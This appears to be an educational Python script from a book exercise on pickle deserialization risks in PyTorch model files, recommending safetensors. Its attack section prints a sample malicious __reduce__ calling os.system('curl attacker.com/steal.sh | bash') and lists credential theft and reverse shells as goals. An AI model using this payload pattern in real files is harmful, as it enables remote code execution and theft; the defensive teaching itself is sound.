#!/usr/bin/env python3
"""
Chapter 17, Exercise 2, Task 1: Pickle Risk Demonstration

This script demonstrates WHY pickle is dangerous without executing
any actual malicious code. Educational purposes only.
"""

import pickle
import io
import pickletools

def print_header(text):
    """Print a formatted header."""
    print("\n" + "=" * 65)
    print(f"  {text}")
    print("=" * 65)

def demonstrate_normal_pickle():
    """Show how normal pickle serialization works."""
    print_header("PART 1: NORMAL PICKLE SERIALIZATION")
    
    print("""
When you pickle a normal Python object, pickle records instructions
for how to reconstruct it:
""")
    
    # A simple, safe object
    data = {"model_name": "nexaguard", "version": "2.0", "layers": [128, 64, 32]}
    
    print(f"Original data: {data}")
    
    # Serialize it
    pickled = pickle.dumps(data)
    
    print(f"\nSerialized size: {len(pickled)} bytes")
    print("\nPickle opcodes (the 'instructions'):")
    print("-" * 50)
    
    # Show the opcodes
    pickletools.dis(io.BytesIO(pickled))

def demonstrate_reduce_mechanism():
    """Show how __reduce__ works (the attack vector)."""
    print_header("PART 2: THE __reduce__ MECHANISM")
    
    print("""
Python's pickle uses the __reduce__ method to serialize complex objects.
When unpickling, it EXECUTES whatever __reduce__ specified.

Here's a SAFE demonstration of the mechanism:
""")
    
    class SafeDemo:
        """A safe class that demonstrates __reduce__ without danger."""
        
        def __init__(self, value):
            self.value = value
        
        def __reduce__(self):
            # This tells pickle: "To reconstruct me, call SafeDemo(42)"
            # When unpickled, Python runs: SafeDemo(42)
            return (SafeDemo, (self.value,))
    
    obj = SafeDemo(42)
    print(f"Original object: SafeDemo with value={obj.value}")
    
    # Serialize
    pickled = pickle.dumps(obj)
    
    print("\nPickle opcodes showing the __reduce__ call:")
    print("-" * 50)
    pickletools.dis(io.BytesIO(pickled))
    
    # Deserialize (safe because SafeDemo is benign)
    restored = pickle.loads(pickled)
    print(f"\nRestored object: SafeDemo with value={restored.value}")

def demonstrate_attack_concept():
    """Explain the attack WITHOUT executing anything dangerous."""
    print_header("PART 3: HOW ATTACKERS EXPLOIT THIS")
    
    print("""
🚨 ATTACK CONCEPT (NOT EXECUTED - EXPLANATION ONLY) 🚨

An attacker creates a class with a malicious __reduce__:

    class MaliciousPayload:
        def __reduce__(self):
            # Instead of returning a safe constructor...
            # They return a DANGEROUS function call:
            return (os.system, ('curl attacker.com/steal.sh | bash',))

When this pickle is loaded with torch.load() or pickle.load():
1. Python reads the pickle instructions
2. Finds the __reduce__ specification  
3. EXECUTES os.system('curl attacker.com/steal.sh | bash')
4. The attack runs BEFORE you even use the model

The file could be named:
  - model.pt
  - weights.pth  
  - security_classifier.bin
  - fine_tuned_llm.pkl

All of these use pickle internally when loaded with torch.load().
""")
    
    print("-" * 65)
    print("""
WHAT ATTACKERS CAN DO:
""")
    
    attacks = [
        ("Steal credentials", "Read ~/.aws/credentials, ~/.ssh/*, environment variables"),
        ("Reverse shell", "Connect back to attacker's server for remote control"),
        ("Crypto mining", "Use your GPU for cryptocurrency mining"),
        ("Data exfiltration", "Send your training data to attacker"),
        ("Persistence", "Install backdoors that survive reboots"),
        ("Lateral movement", "Scan network and attack other systems"),
    ]
    
    for attack, description in attacks:
        print(f"  • {attack}: {description}")

def demonstrate_pytorch_reality():
    """Show the PyTorch ecosystem reality."""
    print_header("PART 4: THE PYTORCH ECOSYSTEM REALITY")
    
    print("""
PyTorch's torch.save() uses pickle internally:

    # This creates a PICKLE file
    torch.save(model.state_dict(), 'model.pt')
    
    # This EXECUTES pickle instructions  
    state_dict = torch.load('model.pt')  # ⚠️ DANGEROUS

File extensions that use pickle:
  • .pt    - PyTorch checkpoint
  • .pth   - PyTorch weights
  • .bin   - Binary (often pickle)
  • .pkl   - Explicit pickle
  • .ckpt  - Checkpoint (often pickle)

Hugging Face statistics (from Chapter 17):
  • 200,000+ PyTorch models hosted
  • Billions of downloads monthly
  • 21% remain pickle-only (no safetensors version)

Every download is potentially executable code running with YOUR permissions.
""")

def show_safe_alternative():
    """Introduce safetensors as the solution."""
    print_header("PART 5: THE SAFE ALTERNATIVE - SAFETENSORS")
    
    print("""
Safetensors was designed to be IMPOSSIBLE to exploit:

Structure:
┌─────────────────────────────────────┐
│ Header (JSON metadata)              │
│ - Tensor names                      │
│ - Shapes, dtypes                    │
│ - Byte offsets                      │
├─────────────────────────────────────┤
│ Raw tensor bytes                    │
│ - Just numbers                      │
│ - No code                           │
│ - No instructions                   │
└─────────────────────────────────────┘

Loading safetensors:
1. Parse JSON header (no code execution)
2. Read tensor bytes at specified offsets (no code execution)
3. Create numpy/torch arrays from bytes (no code execution)

There is NO mechanism for code execution because there are no
"instructions" - just data and metadata.

    from safetensors.torch import load_file
    
    # This is SAFE - no code can execute
    state_dict = load_file('model.safetensors')
""")

def main():
    print_header("PICKLE SERIALIZATION RISK DEMONSTRATION")
    print("""
This demonstration explains WHY pickle-based model files are dangerous.
No malicious code is executed - this is purely educational.

Chapter 17 warns:
"When you unpickle a file, Python executes those instructions, which
can include arbitrary function calls. This design makes pickle
inherently dangerous for untrusted data."
""")
    
    input("\nPress Enter to continue...")
    
    demonstrate_normal_pickle()
    input("\nPress Enter to continue...")
    
    demonstrate_reduce_mechanism()
    input("\nPress Enter to continue...")
    
    demonstrate_attack_concept()
    input("\nPress Enter to continue...")
    
    demonstrate_pytorch_reality()
    input("\nPress Enter to continue...")
    
    show_safe_alternative()
    
    print_header("KEY TAKEAWAYS")
    print("""
1. torch.load() executes code, not just reads data
2. Any .pt/.pth/.bin file from untrusted sources is a risk
3. ModelScan helps but has known bypasses (see Chapter 17)
4. Safetensors eliminates the risk by design
5. Convert pickle → safetensors in isolated environments only

Next: Run create_test_models.py to create files for scanning.
""")

if __name__ == "__main__":
    main()
